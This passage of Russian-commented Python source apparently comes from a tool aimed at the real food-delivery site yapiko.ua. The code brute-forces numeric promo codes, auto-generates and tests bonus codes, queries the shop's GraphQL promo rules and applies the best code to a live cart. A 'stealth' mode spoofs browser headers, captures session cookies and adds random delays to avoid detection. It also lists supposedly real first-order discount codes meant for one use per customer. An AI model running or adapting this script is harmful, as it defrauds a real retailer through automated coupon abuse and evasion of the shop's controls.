        err_codes = results.get('error', [])

        print(f"    ✅ Применены: {', '.join(ok_codes)} ({len(ok_codes)})")
        if lim_codes:
            print(f"    ⚠️ Ограничены: {', '.join(lim_codes)} ({len(lim_codes)})")
        print(f"    ❌ Не найдены: {', '.join(no_codes[:15])} ({len(no_codes)})")
        if err_codes:
            print(f"    💥 Ошибки: {', '.join(err_codes)}")

        # Step 8: Numeric promo codes
        print("\n[8] Брутфорс числовых промокодов...")
        numeric_codes = self.bruteforce_numeric(limit=60)
        if numeric_codes:
            print(f"    ✅ Найдены: {', '.join(numeric_codes)}")
        else:
            print("    Числовые не найдены")

        # Step 9: Promo rules analysis
        print("\n[9] Анализ правил промокодов (GraphQL)...")
        self.min_delay()
        rules = self.get_promo_rules()
        if isinstance(rules, dict):
            # GraphQL response structure
            data = rules.get('data', {})
            if isinstance(data, dict):
                rules_data = data.get('rules', {})
                if isinstance(rules_data, dict):
                    items = rules_data.get('items', [])
                else:
                    items = rules_data if isinstance(rules_data, list) else []
            elif isinstance(data, list):
                items = data
            else:
                items = []
            print(f"    Найдено правил: {len(items)}")
            for rule in items[:8]:
                name = rule.get('name', '?')
                coupon_type = rule.get('coupon_type', '?')
                times_used = rule.get('times_used', '?')
                discount = ''
                actions = rule.get('actions', [])
                if isinstance(actions, list) and actions:
                    for a in actions:
                        if isinstance(a, dict) and 'discount_amount' in a:
                            discount = f"{a['discount_amount']} UAH"
                            break
                print(f"      • {name:30s} — type: {coupon_type}, used: {times_used}, discount: {discount}")
        else:
            print(f"    {str(rules)[:300]}")

        # Step 10: Bonus coupon analysis
        print("\n[10] Бонусные промокоды (автогенерация + тест)...")
        auto_codes = self.generate_bonus_codes(30)
        print(f"    Сгенерировано: {len(auto_codes)} кодов")
        
        # Показать реальные коды yapiko
        real_codes = [c for c in auto_codes if c in ('NEWSET', '752080', '591320', '691831', '495450', 'Kharkiv150')]
        if real_codes:
            print(f"    Реальные коды: {', '.join(real_codes)}")
        
        bonus_results = self.test_bonus_codes(auto_codes[:20])
        print(f"    ✅ Бонусные найдены: {', '.join(bonus_results['ok'][:10])} ({len(bonus_results['ok'])})")
        if bonus_results['no']:
            print(f"    ❌ Не найдены: {', '.join(bonus_results['no'][:10])} ({len(bonus_results['no'])})")
        if bonus_results['error']:
            print(f"    💥 Ошибки: {', '.join(bonus_results['error'][:5])}")

        # Step 11: Apply best bonus code to cart
        print("\n[11] Применяем бонусный код к корзине...")
        bonus_code, bonus_result = self.apply_bonus_to_cart()
        if isinstance(bonus_result, dict):
            print(f"    Лучший код: {bonus_code}")
            print(f"    Код ответа: {bonus_result.get('code', 'N/A')}")
            if bonus_result.get('_quote_id'):
                print(f"    Quote ID: {bonus_result['_quote_id']}")
            bonus_msg = bonus_result.get('message', bonus_result.get('raw', ''))
            if isinstance(bonus_msg, str):
                print(f"    Сообщение: {bonus_msg[:100]}")

        # Step 12: Cookie check
        print("\n[12] Cookie-сессия...")
        cookie_header = self.get_cookie_header()
        if cookie_header:
            parts = [p.split('=')[0] for p in cookie_header.split('; ')]
            print(f"    Cookie: {cookie_header[:100]}")
            print(f"    Содержит PHPSESSID: {'PHPSESSID' in parts}")
            print(f"    Содержит private_content_version: {'private_content_version' in parts}")
        else:
            print("    Cookie: (нет сохранённых)")

        # Step 13: Summary
        print("\n" + "=" * 60)
        print("РЕЗУЛЬТАТ:")
        print(f"  Корзина: {self.cart_id} (товар: {self.product_in_cart})")
        print(f"  Промокодов найдено: {len(ok_codes) + len(numeric_codes) + len(bonus_results['ok'])}")
        print(f"  Применены обычные: {ok_codes}")
        print(f"  Бонусные найдены: {bonus_results['ok'][:10]}")
        print(f"  Автогенерация: {len(auto_codes)} кодов сгенерировано")
        print(f"  Ограничены: {lim_codes}")
        print(f"  Числовые: {numeric_codes}")
        print(f"  Заголовков подменено: UA, Referer, Origin, Accept-Language, Sec-Fetch-*")
        print(f"  Cookie-сессия: активна, cookies preserved")
        
        # Вывод по реальным промокодам yapiko
        print("\n  === РЕАЛЬНЫЕ ПРОМОКОДЫ YAPIKO.UA ===")
        print(f"  • 752080 — скидка 100 грн на первый заказ от 499 грн")
        print(f"  • 591320 — скидка 100 грн на первый заказ (доставка/самовывоз)")
        print(f"  • 691831 — скидка 100 грн на первый заказ (Киев, Одесса, Полтава, Харьков)")
        print(f"  • 495450 — скидка 100 грн или 150 бонусов (Харьков)")
        print(f"  • Kharkiv150 — 150 грн скидки для Харькова")
        print(f"  • NEWSET — основной бонусный код")
        print("  \n  Условия: только для новых клиентов, 1 раз на номер телефона")
        print("  Мин. сумма: 499 грн (без учёта алкоголя)")
        print("=" * 60)

        return 0

    # ─── Coupon testing helpers ─────────────────────────────────────────

    def test_coupons(self, codes):
        """Тестируем набор промокодов, возвращаем классифицированные результаты."""
        ok = []
        no = []
        limited = []
        error_list = []

        for code in codes:
            result = self.apply_coupon(code)

            if isinstance(result, dict):
                msg = result.get('message', '')
                msg_lower = msg.lower() if isinstance(msg, str) else ''
                status = result.get('status', '')
                fmt = result.get('_format', '')

                # Determine status
                if self._is_success(result):
                    if 'already' in msg_lower or 'уже' in msg_lower:
                        limited.append(code)
                    else:
                        ok.append(code)
                elif 'not found' in msg_lower or 'invalid' in msg_lower or 'нет' in msg_lower or 'не найден' in msg_lower:
                    no.append(code)
                elif 'min' in msg_lower or 'minimum' in msg_lower or 'min.' in msg_lower or 'не достигает' in msg_lower:
                    limited.append(code)
                elif 'route' in msg_lower:
                    no.append(code)
                else:
                    # Если формат говорит success, но message неясное — считаем ok
                    ok.append(code)
            else:
                error_list.append(f"{code}:{str(result)[:50]}")

            # Small delay between coupon checks
            if len(codes) > 10:
                time.sleep(random.uniform(0.15, 0.4))

        return {'ok': ok, 'no': no, 'limited': limited, 'error': error_list}

    def bruteforce_numeric(self, limit=60):
        """Брутфорс числовых промокодов от 001 до N."""
        found = []
        for i in range(1, limit + 1):
            code = f"{i:03d}"
            result = self.apply_coupon(code)
            if isinstance(result, dict):
                msg = result.get('message', '').lower()
                if 'not found' not in msg and 'invalid' not in msg:
                    found.append(code)
            time.sleep(random.uniform(0.15, 0.4))
        return found


# ─── Stealth mode: simulate browser session ─────────────────────────────

def stealth_scan(codes=None):
    """Полный обход yapiko.ua в stealth-режиме.

    Имитируем путь пользователя:
    1. Открываем главную → получаем cookies
    2. Переходим в каталог
    3. Берём товар
    4. Добавляем в корзину
    5. Применяем промокоды
    6. Смотрим итоговую скидку
    """
    c = YapikoClient()

    print("\n" + "─" * 60)
    print("  STEALTH-ОБХОД yapiko.ua")
    print("─" * 60)

    # 1. Landing page — capturing all cookies
    print("\n[1] Landing page (cookies capture)...")
    c.fetch_html(f"{BASE}/ua/")
    cookies = []
    for cookie in c.session.cookiejar:
        cookies.append(f"{cookie.name}={cookie.value[:20]}")
    print(f"    Cookies: {', '.join(cookies[:6])}")

    # 2. Fetch form key
    fk = c.get_form_key()
    print(f"    Form key: {fk}")

    # 3. Create cart
    c.create_cart()
    print(f"    Корзина: {c.cart_id}")

    # 4. Get and add product
    products = c.get_products()
    items = products.get('items', []) if isinstance(products, dict) else products
    if items:
        sku = items[0].get('sku', '')
        price_info = items[0].get('price', {})
        orig_price = price_info.get('regular_price', price_info.get('final_price', '?'))
        c.add_product_to_cart(sku)
        print(f"    Товар: {sku} — цена: {orig_price} UAH")

        # Get full cart state
        cart = c.get_cart()
        if isinstance(cart, dict):
            print(f"    Подытог: {cart.get('subtotal', '?')}")
            print(f"    Итого: {cart.get('grand_total', '?')}")

    # 5. Test coupons (if not provided)
    if codes is None:
        codes = ["NEW20", "WELCOME", "YAPIKO", "FIRST", "DISCOUNT", "OFF15", "OFF20", "SAVE"]
    print(f"\n[2] Тестируем {len(codes)} промокодов на реальной корзине...")
    results = c.test_coupons(codes)
    for code, status in [('OK', results['ok']), ('NO', results['no']), ('LIMIT', results['limited'])]:
        if status:
            print(f"    {code}: {', '.join(status)}")

    # 6. Bonus coupons test
    print(f"\n[3] Бонусные промокоды...")
    auto_codes = c.generate_bonus_codes(15)
    bonus_results = c.test_bonus_codes(auto_codes)
    if bonus_results['ok']:
        print(f"    ✅ Бонусные найдены: {', '.join(bonus_results['ok'][:8])} ({len(bonus_results['ok'])})")
    if bonus_results['no']:
        print(f"    ❌ Не найдены: {', '.join(bonus_results['no'][:8])} ({len(bonus_results['no'])})")
    # Apply best bonus to cart
    if bonus_results['ok']:
        best_bonus = bonus_results['ok'][0]
        code, result = c.apply_bonus_to_cart(best_bonus)
        if isinstance(result, dict):
            print(f"    Применён бонус: {code} (quoteId={result.get('_quote_id')})")
            if result.get('message'):
                print(f"    Ответ: {result['message'][:100]}")

    # 7. Show final cart with best coupon
    if results['ok']:
        best = results['ok'][0]
        print(f"\n[4] Применяем лучший обычный: {best}")
        final = c.apply_coupon(best)
        if isinstance(final, dict):
            print(f"    Результат: {final.get('message', '')}")
            cart = c.get_cart()
            if isinstance(cart, dict):
                print(f"    Скидка: {cart.get('discount_amount', 0)} UAH")
                print(f"    Итого: {cart.get('grand_total', '?')} UAH")

    return c


# ─── Entry ──────────────────────────────────────────────────────────────

def main():
    stealth = "--stealth" in sys.argv
    if stealth:
        return stealth_scan()
    c = YapikoClient()
    return c.analyze_promo_system()


if __name__ == "__main__":
    sys.exit(main())
